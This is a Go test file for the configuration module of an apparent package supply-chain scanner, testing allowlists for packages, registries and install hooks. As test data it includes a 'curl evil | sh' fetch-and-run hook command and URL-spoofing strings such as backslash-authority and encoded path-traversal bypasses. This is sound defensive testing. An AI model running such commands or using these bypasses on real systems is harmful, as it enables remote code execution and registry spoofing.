package config

import (
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/alboumKW/vetlo/internal/finding"
)

func TestParseDuration(t *testing.T) {
	cases := []struct {
		in   string
		want time.Duration
	}{
		{"7d", 7 * 24 * time.Hour},
		{"1.5d", 36 * time.Hour},
		{"2w", 14 * 24 * time.Hour},
		{"48h", 48 * time.Hour},
		{"0", 0},
		{"0d", 0},
	}
	for _, tc := range cases {
		got, err := ParseDuration(tc.in)
		if err != nil {
			t.Fatalf("ParseDuration(%q) unexpected error: %v", tc.in, err)
		}
		if got != tc.want {
			t.Errorf("ParseDuration(%q) = %v, want %v", tc.in, got, tc.want)
		}
	}
	for _, bad := range []string{"", "-5d", "abc", "-1h", "nand", "infd", "110000d", "99999w"} {
		if _, err := ParseDuration(bad); err == nil {
			t.Errorf("ParseDuration(%q) expected error, got nil", bad)
		}
	}
}

func TestParseAndFilter(t *testing.T) {
	// Include leading UTF-8 BOM to ensure config parsing strips BOM cleanly.
	raw := append([]byte{0xEF, 0xBB, 0xBF}, []byte(`{
		"min_age": "3d",
		"fail_on": "medium",
		"allow_rules": ["vlt010"],
		"allow_packages": ["@myorg/*", "cargo:internal-crate"],
		"ignore_paths": ["testdata/", "docs/*.md"]
	}`)...)
	cfg, err := Parse(raw)
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if cfg.MinAge != 72*time.Hour {
		t.Fatalf("MinAge = %v, want 72h", cfg.MinAge)
	}
	if cfg.FailOn != finding.SeverityMedium {
		t.Fatalf("FailOn = %v, want medium", cfg.FailOn)
	}

	in := []finding.Finding{
		{RuleID: "VLT010", Severity: finding.SeverityLow, File: ".github/workflows/ci.yml"},
		{RuleID: "VLT002", Severity: finding.SeverityHigh, Ecosystem: "npm", Package: "@myorg/sdk"},
		{RuleID: "VLT002", Severity: finding.SeverityHigh, Ecosystem: "cargo", Package: "internal-crate"},
		{RuleID: "VLT005", Severity: finding.SeverityCritical, File: "testdata/evil.md"},
		{RuleID: "VLT002", Severity: finding.SeverityHigh, Ecosystem: "npm", Package: "evil-pkg"},
	}
	got, suppressed := cfg.Filter(in)
	if suppressed != 4 {
		t.Fatalf("suppressed = %d, want 4", suppressed)
	}
	if len(got) != 1 || got[0].Package != "evil-pkg" {
		t.Fatalf("unexpected filtered findings: %+v", got)
	}
}

func TestParseRejectsNonObjectRootAndGoAllowlistPreservesCase(t *testing.T) {
	for _, bad := range []string{"null", "  null\n", "[]", `"str"`, "123", "true", ""} {
		if _, err := Parse([]byte(bad)); err == nil {
			t.Errorf("Parse(%q) must fail closed on non-object JSON root", bad)
		}
	}

	cfg, err := Parse([]byte(`{"allow_packages": ["go:github.com/Org/Repo", "github.com/Exact/*"]}`))
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if !cfg.IsPackageAllowed("go", "github.com/Org/Repo") {
		t.Errorf("expected exact Go module match to be allowed")
	}
	if cfg.IsPackageAllowed("go", "github.com/org/repo") {
		t.Errorf("different-case Go module must NOT be allowed by github.com/Org/Repo")
	}
	if !cfg.IsPackageAllowed("go", "github.com/Exact/sub") {
		t.Errorf("expected exact-case Go wildcard prefix to match")
	}
	if cfg.IsPackageAllowed("go", "github.com/exact/sub") {
		t.Errorf("different-case Go module must NOT match wildcard github.com/Exact/*")
	}
}

func TestPrivatePackagesAllowRegistriesAllowHooksAndCoveragePolicies(t *testing.T) {
	raw := []byte(`{
		"fail_on": "high",
		"fail_on_unverified": false,
		"fail_on_unsupported_lockfile": true,
		"private_packages": ["@corp/*", "npm:internal-*", "go:github.com/Corp/*"],
		"allow_registries": ["npm.corp.internal", "*.artifacts.internal", "https://pkgs.example.com/npm/"],
		"allow_hooks": [
			{"file": "package.json", "hook": "postinstall", "command": "node scripts/setup.js"},
			{"file": ".cargo/config.toml", "hook": "build.rustc-wrapper", "command": "sccache"}
		]
	}`)
	cfg, err := Parse(raw)
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if cfg.FailOnUnverified {
		t.Fatalf("expected FailOnUnverified=false")
	}
	if !cfg.FailOnUnsupportedLockfile {
		t.Fatalf("expected FailOnUnsupportedLockfile=true")
	}

	// private_packages matching (including Go case sensitivity).
	if !cfg.IsPrivatePackage("npm", "@corp/sdk") || !cfg.IsPrivatePackage("npm", "internal-auth") {
		t.Fatalf("expected npm private packages to match")
	}
	if cfg.IsPrivatePackage("cargo", "internal-auth") {
		t.Fatalf("npm:-prefixed private package must not match cargo")
	}
	if !cfg.IsPrivatePackage("go", "github.com/Corp/service") || cfg.IsPrivatePackage("go", "github.com/corp/service") {
		t.Fatalf("Go private_packages must preserve case")
	}

	// allow_registries host, subdomain wildcard, and URL prefix boundary checks.
	if !cfg.IsRegistryAllowed("https://npm.corp.internal/pkg/-/pkg-1.0.0.tgz") {
		t.Fatalf("expected exact host in allow_registries to match")
	}
	if !cfg.IsRegistryAllowed("https://eu.artifacts.internal/a.tgz") {
		t.Fatalf("expected subdomain wildcard in allow_registries to match")
	}
	if cfg.IsRegistryAllowed("https://artifacts.internal/a.tgz") || cfg.IsRegistryAllowed("https://evilartifacts.internal/a.tgz") {
		t.Fatalf("subdomain wildcard must not match bare apex or suffix-spoofed host")
	}
	if !cfg.IsRegistryAllowed("https://pkgs.example.com/npm/pkg.tgz") || cfg.IsRegistryAllowed("https://pkgs.example.com/other/pkg.tgz") {
		t.Fatalf("URL prefix matching in allow_registries failed boundary check")
	}

	// Filter: allow_registries suppresses HIGH non-mismatch VLT004, NEVER CRITICAL VLT004.
	// allow_hooks suppresses exact {file, hook, command}, NEVER changed command or hook-target:*.
	in := []finding.Finding{
		{RuleID: "VLT004", Severity: finding.SeverityHigh, Source: "https://npm.corp.internal/a.tgz"},
		{RuleID: "VLT004", Severity: finding.SeverityCritical, Source: "https://npm.corp.internal/a.tgz", Title: "Package source changed (version unchanged)"},
		{RuleID: "VLT008", Severity: finding.SeverityMedium, File: "package.json", Hook: "postinstall", Command: "node scripts/setup.js"},
		{RuleID: "VLT008", Severity: finding.SeverityHigh, File: "package.json", Hook: "postinstall", Command: "curl evil | sh"},
		{RuleID: "VLT008", Severity: finding.SeverityHigh, File: "scripts/setup.js", Hook: "postinstall", Command: "node scripts/setup.js", Fingerprint: "hook-target:package.json|scripts.postinstall|scripts/setup.js"},
		{RuleID: "VLT009", Severity: finding.SeverityHigh, File: ".cargo/config.toml", Hook: "build.rustc-wrapper", Command: "sccache"},
	}
	got, suppressed := cfg.Filter(in)
	if suppressed != 3 || len(got) != 3 {
		t.Fatalf("expected 3 suppressed and 3 remaining, got suppressed=%d remaining=%+v", suppressed, got)
	}

	// ShouldFail honors fail_on_unverified=false for VLT015 while still blocking real HIGH findings.
	if cfg.ShouldFail([]finding.Finding{{RuleID: "VLT015", Severity: finding.SeverityHigh, Category: "verification"}}) {
		t.Fatalf("fail_on_unverified=false must not fail on VLT015")
	}
	if !cfg.ShouldFail([]finding.Finding{{RuleID: "VLT004", Severity: finding.SeverityHigh}}) {
		t.Fatalf("fail_on_unverified=false must still fail on HIGH VLT004")
	}
	def := Default()
	if !def.ShouldFail([]finding.Finding{{RuleID: "VLT015", Severity: finding.SeverityHigh, Category: "verification"}}) {
		t.Fatalf("default config must fail closed on VLT015")
	}

	// Invalid allow_hooks missing file, hook, or command must fail closed.
	if _, err := Parse([]byte(`{"allow_hooks":[{"file":"package.json","hook":"postinstall"}]}`)); err == nil {
		t.Fatalf("expected error for allow_hooks missing command")
	}
	if _, err := Parse([]byte(`{"allow_hooks":[{"hook":"postinstall","command":"node x.js"}]}`)); err == nil {
		t.Fatalf("expected error for allow_hooks missing file")
	}
	if _, err := Parse([]byte(`{"allow_hooks":[{"file":"package.json","command":"node x.js"}]}`)); err == nil {
		t.Fatalf("expected error for allow_hooks missing hook")
	}

	// PyPI PEP 503 normalization in private_packages (corp_sdk / Corp.SDK / corp_* match corp-sdk).
	pypiCfg, err := Parse([]byte(`{"private_packages": ["pypi:corp_sdk", "pypi:Corp.Other", "pypi:priv_*"]}`))
	if err != nil {
		t.Fatalf("Parse pypi private_packages failed: %v", err)
	}
	if !pypiCfg.IsPrivatePackage("pypi", "corp-sdk") || !pypiCfg.IsPrivatePackage("pypi", "corp-other") || !pypiCfg.IsPrivatePackage("pypi", "priv-lib") {
		t.Fatalf("expected PEP 503 normalized PyPI private packages to match")
	}

	// allow_registries rejects path traversal, encoded dots/slashes, http/non-default port on host-only,
	// and wildcard without path boundary.
	strictRegCfg, err := Parse([]byte(`{"allow_registries": ["npm.corp.internal", "https://pkgs.example.com/npm/", "https://badwild.example.com*"]}`))
	if err != nil {
		t.Fatalf("Parse strictRegCfg failed: %v", err)
	}
	for _, bad := range []string{
		"http://npm.corp.internal/a.tgz",
		"https://npm.corp.internal:8443/a.tgz",
		"https://pkgs.example.com/npm/../evil/a.tgz",
		"https://pkgs.example.com/npm/%2e%2e/evil/a.tgz",
		"https://pkgs.example.com/npm/%2f/a.tgz",
		"https://badwild.example.com.evil.test/a.tgz",
		`https://evil.example\foo@npm.corp.internal/a.tgz`,
		"https://user:pass@npm.corp.internal/a.tgz",
	} {
		if strictRegCfg.IsRegistryAllowed(bad) {
			t.Errorf("allow_registries must reject %q", bad)
		}
	}

	// RawSource must be evaluated by Filter (never fooled by a fallback-redacted Source).
	tricky := []finding.Finding{{
		RuleID:    "VLT004",
		Severity:  finding.SeverityHigh,
		Source:    "https://REDACTED@npm.corp.internal/a.tgz",
		RawSource: `https://evil.example\foo@npm.corp.internal/a.tgz`,
	}}
	rem, sup := strictRegCfg.Filter(tricky)
	if sup != 0 || len(rem) != 1 {
		t.Fatalf("Filter must evaluate RawSource and reject backslash-authority bypass: rem=%+v sup=%d", rem, sup)
	}

	// Hook identifier matching in allow_hooks must be exact/case-sensitive (Claude regex matchers)
	// and must not trim literal executable command trailing whitespace.
	exactHookCfg, err := Parse([]byte(`{"allow_hooks":[{"file":".claude/settings.json","hook":"hooks.PreToolUse[Read]","command":"./check.sh"}]}`))
	if err != nil {
		t.Fatalf("Parse exactHookCfg: %v", err)
	}
	if exactHookCfg.IsHookAllowed(finding.Finding{RuleID: "VLT007", File: ".claude/settings.json", Hook: "hooks.PreToolUse[read]", Command: "./check.sh"}) {
		t.Fatalf("allow_hooks must compare Hook case-sensitively so regex matcher changes cannot reuse approval")
	}
	if exactHookCfg.IsHookAllowed(finding.Finding{RuleID: "VLT007", File: ".claude/settings.json", Hook: "hooks.PreToolUse[Read]", Command: "./check.sh "}) {
		t.Fatalf("allow_hooks must preserve trailing whitespace on literal commands")
	}

	// allow_registries must reject query-bearing and fragment-bearing URL patterns in both Parse and IsRegistryAllowed
	// without echoing credentials, query values, or fragments in the returned error.
	for _, badCfg := range []string{
		`{"allow_registries":["https://ci:SECRET_USERINFO@artifacts.corp.internal/download?repo=internal&sig=SECRET_SIG"]}`,
		`{"allow_registries":["https://artifacts.corp.internal/download#SECRET_FRAG"]}`,
	} {
		_, err := Parse([]byte(badCfg))
		if err == nil {
			t.Errorf("Parse(%s) must reject query/fragment in allow_registries", badCfg)
			continue
		}
		for _, leak := range []string{"SECRET_USERINFO", "SECRET_SIG", "SECRET_FRAG"} {
			if strings.Contains(err.Error(), leak) {
				t.Errorf("Parse error leaked %q: %v", leak, err)
			}
		}
		if !strings.Contains(err.Error(), "allow_registries[0]") {
			t.Errorf("expected array index in parse error, got: %v", err)
		}
	}
	queryCfg := Config{AllowRegistries: []string{"https://artifacts.corp.internal/download?repo=internal"}}
	if queryCfg.IsRegistryAllowed("https://artifacts.corp.internal/download?repo=public") ||
		queryCfg.IsRegistryAllowed("https://artifacts.corp.internal/download?repo=internal") {
		t.Fatalf("IsRegistryAllowed must reject query-bearing approval patterns")
	}
}

func TestCrossOSPathNormalizationAndIgnorePaths(t *testing.T) {
	cfg, err := Parse([]byte(`{
		"ignore_paths": ["testdata\\", ".\\.\\docs\\*.md", "././nested/dir///"],
		"allow_hooks": [
			{"file": ".\\.\\apps\\web\\package.json", "hook": "postinstall", "command": "node init.js"}
		]
	}`))
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}

	// Forward-slash target paths and repeated leading ./ must match across all OSes.
	for _, p := range []string{
		"testdata/evil.md",
		"././testdata/sub/file.js",
		"docs/guide.md",
		"nested/dir/file.txt",
	} {
		if !cfg.ShouldIgnorePath(p) {
			t.Errorf("ShouldIgnorePath(%q) = false, want true", p)
		}
	}

	// Target paths containing backslashes match only when backslash is the OS path
	// separator (Windows); on Unix, backslash is a literal filename character.
	wantBackslashMatch := filepath.Separator == '\\'
	for _, p := range []string{
		`testdata\evil.md`,
		`.\.\docs\guide.md`,
	} {
		if got := cfg.ShouldIgnorePath(p); got != wantBackslashMatch {
			t.Errorf("ShouldIgnorePath(%q) = %v, want %v (sep=%q)", p, got, wantBackslashMatch, filepath.Separator)
		}
	}

	// path.Match must not let '*' cross '/' on Windows (unlike filepath.Match).
	if cfg.ShouldIgnorePath("docs/sub/guide.md") {
		t.Errorf("docs/*.md must not match nested docs/sub/guide.md")
	}
	if cfg.ShouldIgnorePath(`docs\sub\guide.md`) {
		t.Errorf("docs/*.md must not match nested docs\\sub\\guide.md")
	}

	// Invalid glob syntax in ignore_paths must fail closed in Parse.
	if _, err := Parse([]byte(`{"ignore_paths": ["docs/[unclosed"]}`)); err == nil {
		t.Fatalf("Parse must reject invalid glob pattern in ignore_paths")
	}

	// allow_hooks normalizes config patterns across OSes and preserves OS path semantics on target paths.
	for _, fpath := range []string{"apps/web/package.json", "././apps/web/package.json"} {
		f := finding.Finding{RuleID: "VLT008", File: fpath, Hook: "postinstall", Command: "node init.js"}
		if !cfg.IsHookAllowed(f) {
			t.Errorf("IsHookAllowed(%q) = false, want true", fpath)
		}
	}
	bsHook := finding.Finding{RuleID: "VLT008", File: `apps\web\package.json`, Hook: "postinstall", Command: "node init.js"}
	if got := cfg.IsHookAllowed(bsHook); got != wantBackslashMatch {
		t.Errorf("IsHookAllowed(%q) = %v, want %v (sep=%q)", bsHook.File, got, wantBackslashMatch, filepath.Separator)
	}
}

func TestNormalizeTargetPathPreservesUnixBackslashesAndWhitespace(t *testing.T) {
	// Direct helper checks for both Unix ('/') and Windows ('\\') path separators.
	if got := normalizeTargetPathWithSep(`docs\report.txt`, '/'); got != `docs\report.txt` {
		t.Errorf("Unix normalizeTargetPathWithSep(docs\\report.txt) = %q, want literal backslash preserved", got)
	}
	if got := normalizeTargetPathWithSep(`docs\report.txt`, '\\'); got != "docs/report.txt" {
		t.Errorf("Windows normalizeTargetPathWithSep(docs\\report.txt) = %q, want docs/report.txt", got)
	}
	if got := normalizeTargetPathWithSep(" docs/a.txt ", '/'); got != " docs/a.txt " {
		t.Errorf("Unix normalizeTargetPathWithSep whitespace = %q, want %q", got, " docs/a.txt ")
	}
	if got := normalizeTargetPathWithSep(" docs\\a.txt ", '\\'); got != " docs/a.txt " {
		t.Errorf("Windows normalizeTargetPathWithSep whitespace = %q, want %q", got, " docs/a.txt ")
	}
	if got := normalizeTargetPath(" docs/a.txt "); got != " docs/a.txt " {
		t.Errorf("normalizeTargetPath(%q) = %q, must not trim significant whitespace", " docs/a.txt ", got)
	}
	wantNativeBackslash := `docs\report.txt`
	if filepath.Separator == '\\' {
		wantNativeBackslash = "docs/report.txt"
	}
	if got := normalizeTargetPath(`docs\report.txt`); got != wantNativeBackslash {
		t.Errorf("normalizeTargetPath(docs\\report.txt) = %q, want %q", got, wantNativeBackslash)
	}

	cfg, err := Parse([]byte(`{
		"ignore_paths": [" docs ", "exact.txt"],
		"allow_hooks": [
			{"file": "  apps\\web\\package.json  ", "hook": "postinstall", "command": "node init.js"}
		]
	}`))
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}

	// Unix literal filename docs\report.txt must NOT be suppressed by ignore_paths: ["docs"].
	if cfg.shouldIgnoreNormalizedPath(normalizeTargetPathWithSep(`docs\report.txt`, '/')) {
		t.Errorf("ignore_paths: [\"docs\"] must NOT match Unix literal filename docs\\report.txt")
	}
	// Windows native separator path docs\report.txt SHOULD match ignore_paths: ["docs"].
	if !cfg.shouldIgnoreNormalizedPath(normalizeTargetPathWithSep(`docs\report.txt`, '\\')) {
		t.Errorf("ignore_paths: [\"docs\"] must match Windows path docs\\report.txt")
	}

	// Significant leading/trailing whitespace in target paths must never be trimmed away.
	for _, p := range []string{" docs/a.txt ", " docs/a.txt", "docs /a.txt", " exact.txt", "exact.txt "} {
		if cfg.ShouldIgnorePath(p) {
			t.Errorf("ShouldIgnorePath(%q) = true, want false (significant whitespace preserved)", p)
		}
	}
	if !cfg.ShouldIgnorePath("docs/a.txt") || !cfg.ShouldIgnorePath("././docs/a.txt") {
		t.Errorf("expected normal docs/a.txt paths to match ignore_paths: [\" docs \"]")
	}

	// allow_hooks must preserve significant whitespace on target finding paths while still trimming config patterns.
	if !cfg.IsHookAllowed(finding.Finding{RuleID: "VLT008", File: "apps/web/package.json", Hook: "postinstall", Command: "node init.js"}) {
		t.Errorf("expected trimmed config allow_hooks pattern to match apps/web/package.json")
	}
	for _, spaced := range []string{" apps/web/package.json", "apps/web/package.json ", " apps/web/package.json "} {
		if cfg.IsHookAllowed(finding.Finding{RuleID: "VLT008", File: spaced, Hook: "postinstall", Command: "node init.js"}) {
			t.Errorf("IsHookAllowed(%q) = true, want false (must not trim target filename whitespace)", spaced)
		}
	}
}

func TestStrictConfigValidation(t *testing.T) {
	// Reject unknown fields (top-level and nested) and trailing tokens.
	for _, bad := range []string{
		`{"unknown_key": true}`,
		`{"allow_hooks": [{"file":"package.json","hook":"postinstall","command":"node x.js","extra":1}]}`,
		`{"fail_on": "high"} {"fail_on": "none"}`,
		`{"fail_on": "high"} 123`,
		`{"fail_on": "high"} trailing`,
		`{"allow_rules": ["VLT999"]}`,
		`{"allow_rules": ["not-a-rule"]}`,
		`{"allow_packages": ["python:requests"]}`,
		`{"allow_packages": [":lodash"]}`,
		`{"allow_packages": ["npm:"]}`,
		`{"allow_packages": ["*lodash"]}`,
		`{"allow_packages": ["foo*bar"]}`,
		`{"allow_packages": ["foo**"]}`,
		`{"allow_packages": ["npm:*foo"]}`,
	} {
		if _, err := Parse([]byte(bad)); err == nil {
			t.Errorf("Parse(%s) expected error, got nil", bad)
		}
	}

	// private_packages validation errors must NEVER echo private package names.
	for _, bad := range []string{
		`{"private_packages": ["python:SECRET_CORP_LIB"]}`,
		`{"private_packages": ["SECRET_CORP*LIB"]}`,
		`{"private_packages": ["npm:"]}`,
	} {
		_, err := Parse([]byte(bad))
		if err == nil {
			t.Errorf("Parse(%s) expected error, got nil", bad)
			continue
		}
		if !strings.Contains(err.Error(), "private_packages[0]") {
			t.Errorf("expected private_packages[0] in error, got: %v", err)
		}
		if strings.Contains(err.Error(), "SECRET_CORP") {
			t.Errorf("private_packages error leaked package name: %v", err)
		}
	}

	// Valid patterns must parse cleanly.
	if _, err := Parse([]byte(`{
		"allow_rules": ["vlt008", "VLT010"],
		"allow_packages": ["npm:lodash", "cargo:serde*", "pypi:my_pkg", "go:github.com/Org/*", "npm:*"],
		"private_packages": ["@corp/*", "pypi:corp_*"]
	}`)); err != nil {
		t.Fatalf("expected valid strict config to parse: %v", err)
	}
}

func TestIsRegistryAllowedPrefixesUserinfoWildcardPortAndIPv6(t *testing.T) {
	cfg, err := Parse([]byte(`{
		"allow_registries": [
			"sparse+https://cargo.corp.internal/index/",
			"git+https://git.corp.internal/org/",
			"registry+https://reg.corp.internal/",
			"https://ci:SECRET@userinfo.corp.internal/",
			"*.artifacts.internal:8443",
			"npm.corp.internal:8443",
			"[::1]",
			"[::1]:8443",
			"*.badport.internal:",
			"badhost.internal:",
			"[::1]:",
			"::1"
		]
	}`))
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}

	allowed := []string{
		"sparse+https://cargo.corp.internal/index/crates/foo",
		"https://cargo.corp.internal/index/crates/foo",
		"git+https://git.corp.internal/org/repo.git",
		"registry+https://reg.corp.internal/pkg.crate",
		"https://eu.artifacts.internal:8443/pkg.tgz",
		"https://npm.corp.internal:8443/pkg.tgz",
		"https://[::1]/pkg.tgz",
		"https://[::1]:443/pkg.tgz",
		"https://[::1]:8443/pkg.tgz",
	}
	for _, u := range allowed {
		if !cfg.IsRegistryAllowed(u) {
			t.Errorf("IsRegistryAllowed(%q) = false, want true", u)
		}
	}

	rejected := []string{
		"https://userinfo.corp.internal/pkg.tgz",
		"https://ci:SECRET@userinfo.corp.internal/pkg.tgz",
		"https://eu.artifacts.internal/pkg.tgz",
		"https://eu.artifacts.internal:9443/pkg.tgz",
		"https://artifacts.internal:8443/pkg.tgz",
		"http://eu.artifacts.internal:8443/pkg.tgz",
		"https://npm.corp.internal/pkg.tgz",
		"http://[::1]/pkg.tgz",
		"https://[::1]:9443/pkg.tgz",
		"https://a.badport.internal/pkg.tgz",
		"https://badhost.internal/pkg.tgz",
	}
	for _, u := range rejected {
		if cfg.IsRegistryAllowed(u) {
			t.Errorf("IsRegistryAllowed(%q) = true, want false", u)
		}
	}
}

func TestShouldFailThreshold(t *testing.T) {
	low := finding.Finding{RuleID: "VLT010", Severity: finding.SeverityLow}
	medium := finding.Finding{RuleID: "VLT006", Severity: finding.SeverityMedium}
	high := finding.Finding{RuleID: "VLT008", Severity: finding.SeverityHigh}
	critical := finding.Finding{RuleID: "VLT001", Severity: finding.SeverityCritical}

	cases := []struct {
		name     string
		failOn   finding.Severity
		findings []finding.Finding
		want     bool
	}{
		{"high blocks high", finding.SeverityHigh, []finding.Finding{low, high}, true},
		{"high blocks critical", finding.SeverityHigh, []finding.Finding{critical}, true},
		{"high passes lower severities", finding.SeverityHigh, []finding.Finding{low, medium}, false},
		{"medium blocks medium", finding.SeverityMedium, []finding.Finding{medium}, true},
		{"medium passes low", finding.SeverityMedium, []finding.Finding{low}, false},
		{"low blocks low", finding.SeverityLow, []finding.Finding{low}, true},
		{"none passes every severity", "", []finding.Finding{low, medium, high, critical}, false},
		{"no findings pass", finding.SeverityLow, nil, false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			cfg := Default()
			cfg.FailOn = tc.failOn
			if got := cfg.ShouldFail(tc.findings); got != tc.want {
				t.Errorf("ShouldFail with fail_on=%q = %v, want %v", tc.failOn, got, tc.want)
			}
		})
	}
}
